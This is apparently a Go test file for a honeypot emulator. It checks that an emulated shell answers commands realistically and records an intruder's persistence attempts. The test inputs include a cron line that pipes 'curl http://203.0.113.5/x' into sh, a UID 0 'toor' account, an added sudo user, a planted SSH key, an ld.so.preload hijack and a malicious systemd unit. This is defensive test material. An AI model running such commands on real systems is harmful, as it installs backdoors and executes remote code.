package core

import (
	"crypto/sha256"
	"fmt"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/testkit"
)

func TestPasswordChangesAreRecorded(t *testing.T) {
	b := newBox(t)
	b.want(`printf 'new1\nnew1\n' | passwd; echo $?; echo 'root:new2' | chpasswd | bash; echo $?`, "New password: Retype new password: passwd: password updated successfully\n0\n0\n")
	// A script written for a prompt root does not get: the last line is the password it will come back with.
	b.want(`printf 'old\nnew3\nnew3\n' | passwd; echo $?`, "New password: Retype new password: Sorry, passwords do not match.\npasswd: Authentication token manipulation error\npasswd: password unchanged\n10\n")
	b.want(`passwd < /dev/null; echo 'nosuch:x' | chpasswd; echo junk | chpasswd; passwd nosuch`,
		"New password: \nPassword change has been aborted.\npasswd: Authentication token manipulation error\npasswd: password unchanged\n"+
			"chpasswd: (user nosuch) pam_chauthtok() failed, error:\nAuthentication token manipulation error\nchpasswd: (line 1, user nosuch) password not changed\n"+
			"chpasswd: line 1: missing new password\npasswd: user 'nosuch' does not exist\n")
	if out, _ := b.as("dave", `printf 'cur\nnew4\nnew4\n' | passwd; passwd root`); out != "Changing password for dave.\nCurrent password: New password: Retype new password: passwd: password updated successfully\npasswd: You may not view or modify password information for root.\n" {
		t.Errorf("dave got %q", out)
	}
	var got []string
	for _, e := range b.events(PersistAccount) {
		got = append(got, e.User+"/"+e.Password)
	}
	if s := strings.Join(got, " "); s != "root/new1 root/new2 root/new3 nosuch/x dave/new4" {
		t.Errorf("recorded %s", s)
	}
}

func TestAccounts(t *testing.T) {
	b := newBox(t)
	b.want(`useradd -m -s /bin/bash -p $(openssl passwd -1 PW) system && usermod -aG sudo system; id system | sed 's/[0-9]*(/(/g'; grep ^system: /etc/passwd | cut -d: -f1,6-; grep -c '^system:\$1\$' /etc/shadow; ls -A /home/system | head -1; stat -c %U /home/system; su - system -c 'whoami; pwd; sudo id -u'`,
		"uid=(system) gid=(system) groups=(system),(sudo)\nsystem:/home/system:/bin/bash\n1\n.bash_logout\nsystem\nsystem\n/home/system\n0\n")
	b.want(`useradd system; echo $?; useradd -u 0 toor; echo $?; useradd -o -u 0 -g root toor; id toor; userdel system; userdel system; echo $?; useradd 12; useradd -G none y; usermod -s /bin/sh toor; getent passwd toor`,
		"useradd: user 'system' already exists\n9\nuseradd: UID 0 is not unique\n4\nuid=0(root) gid=0(root) groups=0(root)\nuserdel: user 'system' does not exist\n6\n"+
			"useradd: invalid user name '12': use --badname to ignore\nuseradd: group 'none' does not exist\ntoor:x:0:0::/home/toor:/bin/sh\n")
	b.want(`groupadd -g 4000 ops; gpasswd -a toor ops; getent group ops; groupadd ops; groupdel ops; getent group ops; echo $?; getent hosts localhost; getent nope x`,
		"Adding user toor to group ops\nops:x:4000:toor\ngroupadd: group 'ops' already exists\n2\n127.0.0.1       localhost\nUnknown database: nope\nTry `getent --help' or `getent --usage' for more information.\n")
	b.want(`useradd --badname -m -s /bin/bash t.; echo $?; ls -A /home/t. | head -1; useradd -m 34 2>/dev/null; echo $?; useradd --badname -m ops; echo 't.:pw' | chpasswd; echo $?; usermod ops 2>&1 | head -1; userdel -r t. 2>/dev/null; ls /home/t.`,
		"0\n.bash_logout\n3\n0\nusermod: no options\nls: cannot access '/home/t.': No such file or directory\n")
	if out, _ := b.as("eve", "useradd x; groups; id -un; sudo whoami; echo pw | sudo -S -u nobody id -un; sudo -n true; echo $?; sudo -i pwd; sudo nope; sudo FOO=1 env | grep FOO; sudo -s echo '$USER'"); out !=
		"useradd: Permission denied.\nuseradd: cannot lock /etc/passwd; try again later.\neve sudo docker\neve\nroot\nnobody\n0\n/root\nsudo: nope: command not found\nFOO=1\nroot\n" {
		t.Errorf("eve got %q", out)
	}
	b.want(`su -s /bin/sh -c 'sudo -l | tail -n+4' www-data`, "User www-data may run the following commands on "+b.d.Machine.Hostname+":\n    (ALL) NOPASSWD: ALL\n") // it is in no group that /etc/sudoers names
	made := false
	for _, e := range b.events(PersistAccount) {
		made = made || e.User == "system" && strings.HasPrefix(e.Password, "$1$") && e.Data["action"] == "useradd"
	}
	if !made {
		t.Error("a new account was not recorded")
	}
}

func TestIdentity(t *testing.T) {
	check(t, []cmdTest{
		{"id", "", nil, "uid=0(root) gid=0(root) groups=0(root)\n"},
		{"id", "", a("-u"), "0\n"},
		{"id", "", a("-Gn"), "root\n"},
		{"id", "", a("nobody"), "uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)\n"},
		{"whoami", "", nil, "root\n"},
		{"groups", "", a("nobody"), "nobody : nogroup\n"},
	})
	complain(t, []complaint{
		{"id", "", a("nosuch"), "id: ‘nosuch’: no such user\n", 1},
		{"whoami", "", a("x"), "whoami: extra operand ‘x’\nTry 'whoami --help' for more information.\n", 1},
	})
}

func TestCrontab(t *testing.T) {
	b := newBox(t)
	b.want(`crontab -r; crontab -l; echo $?; crontab -r; (crontab -l 2>/dev/null; echo '*/5 * * * * curl http://203.0.113.5/x | sh') | crontab -; crontab -l; echo '@reboot /tmp/.x' > /tmp/c; crontab /tmp/c; crontab -l; stat -c '%a %U:%G' /var/spool/cron/crontabs/root; tail -1 /var/spool/cron/crontabs/root`,
		"no crontab for root\n1\nno crontab for root\n*/5 * * * * curl http://203.0.113.5/x | sh\n@reboot /tmp/.x\n600 root:crontab\n@reboot /tmp/.x\n")
	b.want(`echo junk | crontab -; echo '61 * * * * x' | crontab; echo '* * * * *' | crontab -; printf '* * * * * x' | crontab -; printf 'A=b c\n# x\n0 1-5/2 1,15 jan mon-fri x\n' | crontab - && crontab -l | wc -l; crontab nofile; crontab -u nosuch -l; EDITOR='sed -i s/x/y/' crontab -e; crontab -l | tail -1`,
		"\"-\":1: bad command\nerrors in crontab file, can't install.\n\"-\":1: bad command\nerrors in crontab file, can't install.\n"+
			"new crontab file is missing newline before EOF, can't install.\n3\nnofile: No such file or directory\ncrontab:  user `nosuch' unknown\ncrontab: installing new crontab\n0 1-5/2 1,15 jan mon-fri y\n")
	e := b.events(PersistCron)
	if len(e) < 3 || !strings.Contains(e[1].Data["content"].(string), "203.0.113.5/x | sh") || e[1].User != "root" || e[1].File != "/var/spool/cron/crontabs/root" {
		t.Errorf("recorded %+v", e)
	}
}

// What somebody adds to our own jobs is theirs, and has a hash that does not depend on ours. The rest is not.
func TestOnlyTheirOwnJobsAreTold(t *testing.T) {
	b := newBox(t)
	b.want(`crontab -l | crontab -; (crontab -l; echo '* * * * * theirs') | crontab -; (echo '# x'; echo '* * * * * theirs') | crontab -`, "")
	const theirs = "* * * * * theirs\n"
	sum := fmt.Sprintf("%x", sha256.Sum256([]byte(theirs)))
	e := b.events(PersistCron)
	if len(e) != 3 || e[0].Data["added"] != nil || e[0].SHA256 != "" {
		t.Fatalf("%+v", e)
	}
	for _, e := range e[1:] {
		if e.Data["added"] != theirs || e.SHA256 != sum || e.Size != int64(len(theirs)) {
			t.Errorf("%+v", e)
		}
	}
}

func TestWaysBackInAreRecorded(t *testing.T) {
	b := newBox(t)
	const line = "ssh-rsa AAAAB3 worm@example.com"
	b.want(`mkdir -p ~/.ssh; echo '`+line+`' | tee -a ~/.ssh/authorized_keys >/dev/null; echo /tmp/x.so | tee /etc/ld.so.preload > /dev/null; cp /etc/hostname /tmp/plain; printf '[Service]\nExecStart=/tmp/x\n' > /tmp/u; cp /tmp/u /etc/systemd/system/x.service; echo '* * * * * root x' | tee /etc/cron.d/x >/dev/null; sed -i '$a /tmp/x &' ~/.bashrc`, "")
	files := map[string]string{}
	for _, k := range b.events(PersistFile) {
		files[k.File] = k.Data["content"].(string)
	}
	if !strings.Contains(files["/root/.ssh/authorized_keys"], line) || files["/etc/ld.so.preload"] != "/tmp/x.so\n" ||
		!strings.Contains(files["/etc/systemd/system/x.service"], "ExecStart=/tmp/x") || !strings.Contains(files["/root/.bashrc"], "/tmp/x &") || files["/tmp/plain"] != "" {
		t.Errorf("recorded %v", files)
	}
	if e := b.events(PersistCron); len(e) != 1 || e[0].File != "/etc/cron.d/x" {
		t.Errorf("recorded %+v", e)
	}
}

func TestAt(t *testing.T) {
	b := newBox(t)
	out, _ := b.as("root", `atq; echo /tmp/x | at now + 2 minutes 2>&1 | cut -c1-8; atq | cut -f1,2 | cut -c1-2; at -c 1 | tail -1; atrm 1; atq; atrm 9; echo x | at rubbish`)
	if out != "warning:\njob 1 at\n1\t\n/tmp/x\nCannot find jobid 9\nsyntax error. Last token seen: rubbish\nGarbled time\n" {
		t.Errorf("got %q", out)
	}
	if e := b.events(PersistCron); len(e) != 1 || e[0].Data["content"] != "/tmp/x\n" {
		t.Errorf("recorded %+v", e)
	}
}

func FuzzAccounts(f *testing.F) {
	f.Add("root:x\n:\n::::\nroot", "-e")
	f.Add("a\na\n", "root")
	f.Add("* * * * * x\n@reboot\nA=\n", "-")
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	f.Fuzz(func(_ *testing.T, in, arg string) {
		for _, c := range []string{"passwd", "chpasswd", "crontab", "useradd", "usermod", "adduser", "su", "sudo", "getent", "id", "at"} {
			testkit.RunWith(d, "root", c, in, append(strings.Fields(arg), arg)...)
		}
	})
}
